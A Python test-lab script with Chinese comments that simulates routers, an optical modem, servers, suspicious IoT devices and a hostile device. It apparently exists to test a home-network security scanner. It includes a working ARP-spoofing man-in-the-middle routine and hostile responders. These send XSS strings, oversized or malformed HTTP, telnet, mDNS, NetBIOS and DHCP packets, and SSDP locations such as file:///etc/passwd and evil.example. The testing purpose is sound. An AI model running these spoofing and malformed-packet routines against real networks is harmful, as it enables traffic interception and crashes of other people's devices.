#!/usr/bin/env python3
"""HomeNet Guard 测试实验室：扩展场景（run_more.sh）用到的模拟设备（仅 Python 3 标准库）。

用法（在对应的网络命名空间里运行）：
    more_services.py ROLE --iface IFACE --ip IP [--ready FILE] [角色参数]

ROLE:
  gateway   可配置的家用路由器：DNS、DHCP、telnet、HTTP、UPnP IGD（外网地址/映射可配）、NAT-PMP
  arpspoof  ARP 欺骗者：用 AF_PACKET 原始套接字持续告诉受害者“网关 IP 在我这里”，并抢答网关的 ARP 请求
  ont       上游光猫（华为 EchoLife HG8546M 风格）：HTTP 管理页、telnet 登录、TR-069 7547
  srv       家用服务器：FTP、无认证 Docker API(2375)、无认证 memcached
  iotbad    可疑 IoT：4444 静默监听（无 shell 提示）、37215（华为 HG532 UPnP 端口）
  vnc       未知设备：VNC 5900（RFB 003.008）
  hostile   恶意设备：超大/畸形响应、无尽 telnet、指向外网和 file:// 的 SSDP LOCATION、
            畸形 mDNS/NetBIOS/DHCP、标题里带 <script>

复用 services.py 里的 TCP/HTTP/DNS/DHCP/SSDP/telnet 基础实现。
"""

import argparse
import os
import random
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import services as S  # noqa: E402

XSS = "<script>alert(1)</script>"


def log(*a):
    print(f"[{ARGS.role}]", *a, file=sys.stderr, flush=True)


def mac_bytes(m):
    return bytes(int(x, 16) for x in m.split(":"))


def iface_mac(iface):
    with open(f"/sys/class/net/{iface}/address") as f:
        return f.read().strip()


# --------------------------------------------------------------------------- gateway


def natpmp_responder(wan_ip):
    """NAT-PMP（RFC 6886）：只回答“外网地址”请求（opcode 0），映射请求一律拒绝（结果码 2）。"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 5351))
    t0 = time.time()

    def loop():
        while True:
            try:
                buf, addr = s.recvfrom(1024)
            except OSError:
                continue
            if len(buf) < 2 or buf[0] != 0:
                continue
            epoch = int(time.time() - t0) + 1000
            if buf[1] == 0:
                resp = struct.pack("!BBHI", 0, 128, 0, epoch) + socket.inet_aton(wan_ip)
            else:
                resp = struct.pack("!BBHI", 0, 128 + buf[1], 2, epoch) + b"\0" * 8
            log("NAT-PMP request", buf[:2].hex(), "from", addr)
            try:
                s.sendto(resp, addr)
            except OSError:
                pass

    threading.Thread(target=loop, daemon=True).start()


def role_gateway(a):
    ip = a.ip
    prefix = ip.rsplit(".", 1)[0]
    S.dns_server(ip, "clean")
    if not a.no_dhcp:
        S.dhcp_server(a.iface, ip, ip, ip, S.pool(prefix, 100))
    S.tcp_service(23, S.telnet_login("TL-WDR5620"))
    S.http_service(80, {("GET", "*"): S.html_page("TL-WDR5620")}, "TP-LINK HTTPD/1.0")
    if not a.no_upnp:
        if a.mappings == "dirty":
            mappings = [
                (8554, "TCP", f"{prefix}.20", 554, "ipc-rtsp"),
                (51413, "UDP", f"{prefix}.40", 51413, "Transmission at 51413"),
            ]
        else:
            mappings = []
        S.http_service(
            1900,
            {
                ("GET", "/igd.xml"): lambda h, b: (200, {"Content-Type": "text/xml"}, S.IGD_DESC.encode()),
                ("POST", "/ctl/IPConn"): S.igd_control(mappings, a.wan_ip),
            },
            "TP-LINK/TL-WDR5620 UPnP/1.0 miniupnpd/1.9",
        )
        S.ssdp_responder(ip, f"http://{ip}:1900/igd.xml", "Linux/2.6 UPnP/1.0 miniupnpd/1.9")
    if a.natpmp:
        natpmp_responder(a.wan_ip)


# --------------------------------------------------------------------------- ARP 欺骗


def arp_frame(dst_mac, src_mac, op, sha, spa, tha, tpa):
    eth = mac_bytes(dst_mac) + mac_bytes(src_mac) + b"\x08\x06"
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op)
    arp += mac_bytes(sha) + socket.inet_aton(spa) + mac_bytes(tha) + socket.inet_aton(tpa)
    return eth + arp


def role_arpspoof(a):
    """像 arpspoof/ettercap 一样定向毒化受害者的邻居表：网关 IP → 本机 MAC。

    1. 每 0.3 秒向受害者单播一个 ARP 应答“<网关 IP> is-at <我的 MAC>”（覆盖内核的 locktime）；
    2. 受害者询问网关 MAC（广播或单播探测）时立即抢答。
    本机开启转发（关闭 ICMP 重定向），受害者发给网关的流量被透明转发，所以网络照常可用——这正是
    真实 ARP 中间人的样子。
    """
    me = iface_mac(a.iface)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    s.bind((a.iface, 0x0806))
    poison = arp_frame(a.victim_mac, me, 2, me, a.spoof_ip, a.victim_mac, a.victim_ip)

    def periodic():
        while True:
            try:
                s.send(poison)
            except OSError as e:
                log("send failed", e)
            time.sleep(0.3)

    def answer():
        r = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
        r.bind((a.iface, 0x0806))
        while True:
            try:
                f = r.recv(2048)
            except OSError:
                continue
            if len(f) < 42:
                continue
            op = struct.unpack("!H", f[20:22])[0]
            sha = ":".join(f"{b:02x}" for b in f[22:28])
            spa = socket.inet_ntoa(f[28:32])
            tpa = socket.inet_ntoa(f[38:42])
            if op == 1 and tpa == a.spoof_ip and spa != a.spoof_ip and sha != me:
                # 抢答两次：真网关也会回答，后到的会被 locktime 挡住或覆盖，周期性应答兜底。
                for _ in range(2):
                    try:
                        s.send(arp_frame(sha, me, 2, me, a.spoof_ip, sha, spa))
                    except OSError:
                        pass
                    time.sleep(0.02)

    threading.Thread(target=periodic, daemon=True).start()
    threading.Thread(target=answer, daemon=True).start()
    log(f"poisoning {a.victim_ip}({a.victim_mac}): {a.spoof_ip} is-at {me}")


# --------------------------------------------------------------------------- 上游光猫


ONT_PAGE = (
    '<html><head><meta charset="utf-8"><title>HUAWEI EchoLife HG8546M</title></head>'
    "<body><div id=login>EchoLife HG8546M GPON Terminal — 帐户 / 密码</div></body></html>"
)


def role_ont(a):
    S.http_service(
        80,
        {("GET", "*"): lambda h, b: (200, {"Content-Type": "text/html; charset=utf-8"}, ONT_PAGE.encode())},
        "HuaweiHTTPd/1.0",
    )
    S.tcp_service(23, S.telnet_login("HG8546M"))

    def cwmp(h, b):
        # TR-069 连接请求端口：需要 Digest 认证（真实光猫的行为）。
        return (
            401,
            {
                "WWW-Authenticate": 'Digest realm="HuaweiHomeGateway", nonce="1a2b3c", qop="auth"',
                "Content-Type": "text/html",
            },
            b"<html><head><title>401 Unauthorized</title></head></html>",
        )

    S.http_service(7547, {("GET", "*"): cwmp}, "HuaweiHomeGateway")


# --------------------------------------------------------------------------- 各类服务


def ftp_handler(sock, addr):
    sock.sendall(b"220 (vsFTPd 3.0.3)\r\n")
    sock.settimeout(5)
    try:
        while True:
            d = sock.recv(1024)
            if not d:
                return
            cmd = d.split(b" ", 1)[0].strip().upper()
            if cmd == b"USER":
                sock.sendall(b"331 Please specify the password.\r\n")
            elif cmd == b"QUIT":
                sock.sendall(b"221 Goodbye.\r\n")
                return
            else:
                sock.sendall(b"530 Please login with USER and PASS.\r\n")
    except OSError:
        pass


DOCKER_VERSION = (
    '{"Platform":{"Name":"Docker Engine - Community"},"Version":"24.0.7","ApiVersion":"1.43",'
    '"MinAPIVersion":"1.12","GitCommit":"311b9ff","GoVersion":"go1.20.10","Os":"linux","Arch":"amd64",'
    '"KernelVersion":"5.15.0-91-generic"}'
)


def json_resp(status, body):
    return lambda h, b: (status, {"Content-Type": "application/json", "Api-Version": "1.43"}, body.encode())


def memcached_handler(sock, addr):
    while True:
        d = S.recv_some(sock)
        if not d:
            return
        line = d.strip().lower()
        if line == b"version":
            sock.sendall(b"VERSION 1.6.21\r\n")
        elif line.startswith(b"stats"):
            sock.sendall(b"STAT pid 1\r\nSTAT version 1.6.21\r\nEND\r\n")
        else:
            sock.sendall(b"ERROR\r\n")


def role_srv(a):
    S.tcp_service(21, ftp_handler)
    S.http_service(
        2375,
        {("GET", "/version"): json_resp(200, DOCKER_VERSION), ("GET", "*"): json_resp(404, '{"message":"page not found"}')},
        "Docker/24.0.7 (linux)",
    )
    S.tcp_service(11211, memcached_handler)


def role_iotbad(a):
    # 4444：常见的反弹 shell/后门端口。只静默接受连接，不给出任何提示符。
    S.tcp_service(4444, lambda sock, addr: S.hold_open(sock, 5))
    # 37215：华为 HG532 的 UPnP 控制端口（CVE-2017-17215）。
    S.http_service(37215, {("GET", "*"): lambda h, b: (404, {"Content-Type": "text/xml"}, b"")}, "mini_httpd/1.19")


def role_vnc(a):
    def h(sock, addr):
        sock.sendall(b"RFB 003.008\n")
        S.hold_open(sock, 5)

    S.tcp_service(5900, h)


# --------------------------------------------------------------------------- 恶意设备


def stream(sock, first, chunk, total):
    sock.sendall(first)
    sent = 0
    while sent < total:
        sock.sendall(chunk)
        sent += len(chunk)


def hostile_http_huge(sock, addr):
    # 不带 Content-Length 的“无尽”网页：标题里带脚本，后面跟最多 200MB 垃圾。
    S.recv_some(sock)
    head = (
        "HTTP/1.1 200 OK\r\nServer: " + XSS + "\r\nContent-Type: text/html\r\n\r\n"
        "<html><head><title>" + XSS + "</title></head><body>"
    ).encode()
    stream(sock, head, b"A" * 65536, 200 * 1024 * 1024)


def hostile_http_chunk(sock, addr):
    # 超大 chunk 长度（会让朴素的 start + size 溢出）。
    S.recv_some(sock)
    sock.sendall(
        b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nContent-Type: text/html\r\n\r\n"
        b"ffffffffffffffff\r\n<title>chunk</title>\r\n0\r\n\r\n"
    )
    S.hold_open(sock, 3)


def hostile_http_headers(sock, addr):
    # 永远不结束的响应头（每 50ms 一行）。
    S.recv_some(sock)
    sock.sendall(b"HTTP/1.1 200 OK\r\n")
    i = 0
    while i < 100000:
        sock.sendall(f"X-Junk-{i}: {'z' * 200}\r\n".encode())
        i += 1
        time.sleep(0.05)


def hostile_http_unicode(sock, addr):
    # 小写后字节长度会变的字符（İ、Ⱥ）放在 <title> 前面，标题是中文。
    S.recv_some(sock)
    body = ("İ" * 7 + "Ⱥ" * 3 + "<html><head><title>中文管理页面</title></head></html>").encode()
    sock.sendall(b"HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: "
                 + str(len(body)).encode() + b"\r\n\r\n" + body)


def hostile_telnet(sock, addr):
    # 无尽的 telnet 流：IAC 协商轰炸 + 随机字节 + 未结束的子协商，最多 200MB。
    rnd = random.Random(1)
    junk = bytes(rnd.getrandbits(8) for _ in range(8192))
    first = b"\xff\xfd\x18\xff\xfb\x01" + b"\xff\xfb\x03" * 500 + b"\r\n" + XSS.encode() + b" login: \xff\xfa\x18"
    stream(sock, first, junk + b"\xff\xfd\x01" * 100, 200 * 1024 * 1024)


def hostile_binary(sock, addr):
    stream(sock, b"\x00\xff" * 16, bytes(range(256)) * 256, 1024 * 1024)


HOSTILE_DESC = (
    '<?xml version="1.0"?><root xmlns="urn:schemas-upnp-org:device-1-0">'
    "<URLBase>http://8.8.8.8/</URLBase>"
    "<device><deviceType>urn:schemas-upnp-org:device:InternetGatewayDevice:1</deviceType>"
    "<friendlyName>&lt;script&gt;alert(1)&lt;/script&gt;</friendlyName>"
    "<manufacturer>Evil &amp; Co</manufacturer><modelName>X1</modelName>"
    "<serviceList><service><serviceType>urn:schemas-upnp-org:service:WANIPConnection:1</serviceType>"
    "<controlURL>http://8.8.8.8/ctl</controlURL></service>"
    "<service><serviceType>urn:schemas-upnp-org:service:WANPPPConnection:1</serviceType>"
    "<controlURL>file:///etc/passwd</controlURL></service></serviceList>"
    "</device></root>"
) + "<!--" + "x" * 300000 + "-->"


def hostile_ssdp(ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 1900))
    mreq = socket.inet_aton("239.255.255.250") + socket.inet_aton(ip)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
    igd = "urn:schemas-upnp-org:device:InternetGatewayDevice:1"

    def resp(loc, st=igd, extra=""):
        return (
            "HTTP/1.1 200 OK\r\nCACHE-CONTROL: max-age=1800\r\nEXT:\r\n"
            f"LOCATION: {loc}\r\nSERVER: {XSS}\r\nST: {st}\r\nUSN: uuid:evil::{st}\r\n{extra}\r\n"
        ).encode()

    packets = [
        resp("http://8.8.8.8/x.xml"),
        resp("file:///etc/passwd"),
        resp("http://192.168.50.1:1900/igd.xml"),  # 指向别的设备（网关）
        resp("http://evil.example/desc.xml"),
        resp("gopher://8.8.8.8:80/_GET"),
        resp(f"http://{ip}:49152/desc.xml"),  # 唯一指向自己的
        b"HTTP/1.1 200 OK\r\n" + b"X" * 3000 + b"\r\nLOCATION:" + bytes(range(256)) + b"\r\n\r\n",
        b"\x00\xff" * 700,
        b"HTTP/1.1 200 OK\r\nLOCATION: http://8.8.8.8/" + b"a" * 4000 + b"\r\n\r\n",
    ]

    def loop():
        while True:
            try:
                buf, addr = s.recvfrom(2048)
            except OSError:
                continue
            if not buf.startswith(b"M-SEARCH"):
                continue
            for p in packets:
                try:
                    s.sendto(p, addr)
                except OSError:
                    pass

    threading.Thread(target=loop, daemon=True).start()


def hostile_mdns(ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 5353))
    mreq = socket.inet_aton("224.0.0.251") + socket.inet_aton(ip)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(ip))
    rnd = random.Random(2)

    def hdr(an, qd=0, ns=0, ar=0, tid=0):
        return struct.pack("!HHHHHH", tid, 0x8400, qd, an, ns, ar)

    svc = "_http._tcp.local"
    xss_label = XSS.encode()
    good = (
        hdr(3)
        + S.rr(svc, 12, bytes([len(xss_label)]) + xss_label + S.dns_name(svc), 120)
        + bytes([len(xss_label)]) + xss_label + S.dns_name(svc)
        + struct.pack("!HHIH", 33, 1, 120, 6 + len(S.dns_name("evil.local")))
        + struct.pack("!HHH", 0, 0, 80) + S.dns_name("evil.local")
        + S.rr("evil.local", 1, socket.inet_aton(ip))
    )
    packets = [
        bytes(rnd.getrandbits(8) for _ in range(600)),
        hdr(65535),  # 声称 65535 条应答，实际没有
        hdr(1) + b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 120, 4) + socket.inet_aton(ip),  # 压缩指针指向自己
        hdr(1) + b"\x3f" + b"a" * 10,  # 标签长度越界
        hdr(1) + S.dns_name("x.local") + struct.pack("!HHIH", 16, 1, 120, 60000) + b"md=evil",  # rdlength 越界
        hdr(2) + S.rr("y.local", 16, b"\xffmd=" + b"m" * 10, 120),  # TXT 内部长度越界
        good,
        b"\x00" * 11,
    ]

    def loop():
        while True:
            try:
                buf, addr = s.recvfrom(9000)
            except OSError:
                continue
            if len(buf) < 12 or buf[2] & 0x80:
                continue  # 应答，不是查询
            for p in packets:
                for dst in (addr, ("224.0.0.251", 5353)):
                    try:
                        s.sendto(p, dst)
                    except OSError:
                        pass

    threading.Thread(target=loop, daemon=True).start()


def hostile_netbios():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("0.0.0.0", 137))

    def loop():
        while True:
            try:
                buf, addr = s.recvfrom(1024)
            except OSError:
                continue
            # 声称有 255 个名字，但报文在 57 字节处就结束了；再来一个随机垃圾。
            pkt = buf[:2] + b"\x84\x00" + b"\x00" * 52 + b"\xff"
            for p in (pkt, pkt[:20], os.urandom(300)):
                try:
                    s.sendto(p, addr)
                except OSError:
                    pass

    threading.Thread(target=loop, daemon=True).start()


def hostile_dhcp(iface, ip):
    """回应 DHCPDISCOVER 的畸形 OFFER：选项长度越界、只有 3 字节的“网关地址”。"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    s.setsockopt(socket.SOL_SOCKET, S.SO_BINDTODEVICE, iface.encode() + b"\0")
    s.bind(("0.0.0.0", 67))

    def loop():
        while True:
            try:
                buf, addr = s.recvfrom(2048)
            except OSError:
                continue
            if len(buf) < 240 or buf[0] != 1:
                continue
            p = bytearray(240)
            p[0], p[1], p[2] = 2, 1, 6
            p[4:8] = buf[4:8]
            p[28:44] = buf[28:44]
            p[236:240] = b"\x63\x82\x53\x63"
            bad1 = bytes(p) + bytes([53, 1, 2, 3, 3, 192, 168, 50]) + bytes([6, 250, 1, 2, 3])  # 越界
            bad2 = bytes(p) + bytes([53, 1, 2, 54])  # 选项被截断
            for pkt in (bad1, bad2, bytes(p[:100])):
                try:
                    s.sendto(pkt, ("255.255.255.255", 68))
                except OSError:
                    pass

    threading.Thread(target=loop, daemon=True).start()


def role_hostile(a):
    S.tcp_service(80, hostile_http_huge)
    S.tcp_service(8080, hostile_http_chunk)
    S.tcp_service(8081, hostile_http_headers)
    S.tcp_service(8088, hostile_http_unicode)
    S.tcp_service(23, hostile_telnet)
    S.tcp_service(4444, hostile_binary)
    S.http_service(49152, {("GET", "*"): lambda h, b: (200, {"Content-Type": "text/xml"}, HOSTILE_DESC.encode())},
                   XSS)
    hostile_ssdp(a.ip)
    hostile_mdns(a.ip)
    hostile_netbios()
    hostile_dhcp(a.iface, a.ip)


ROLES = {
    "gateway": role_gateway,
    "arpspoof": role_arpspoof,
    "ont": role_ont,
    "srv": role_srv,
    "iotbad": role_iotbad,
    "vnc": role_vnc,
    "hostile": role_hostile,
}


def main():
    global ARGS
    p = argparse.ArgumentParser()
    p.add_argument("role", choices=ROLES)
    p.add_argument("--iface", required=True)
    p.add_argument("--ip", required=True)
    p.add_argument("--ready")
    # gateway
    p.add_argument("--wan-ip", default="58.20.1.2")
    p.add_argument("--mappings", choices=["none", "dirty"], default="none")
    p.add_argument("--natpmp", action="store_true")
    p.add_argument("--no-upnp", action="store_true")
    p.add_argument("--no-dhcp", action="store_true")
    # arpspoof
    p.add_argument("--victim-ip")
    p.add_argument("--victim-mac")
    p.add_argument("--spoof-ip")
    ARGS = p.parse_args()
    S.ARGS = ARGS
    ROLES[ARGS.role](ARGS)
    log(f"started ip={ARGS.ip}")
    if ARGS.ready:
        with open(ARGS.ready, "w") as f:
            f.write(str(os.getpid()))
    while True:
        time.sleep(3600)


ARGS = None
if __name__ == "__main__":
    main()
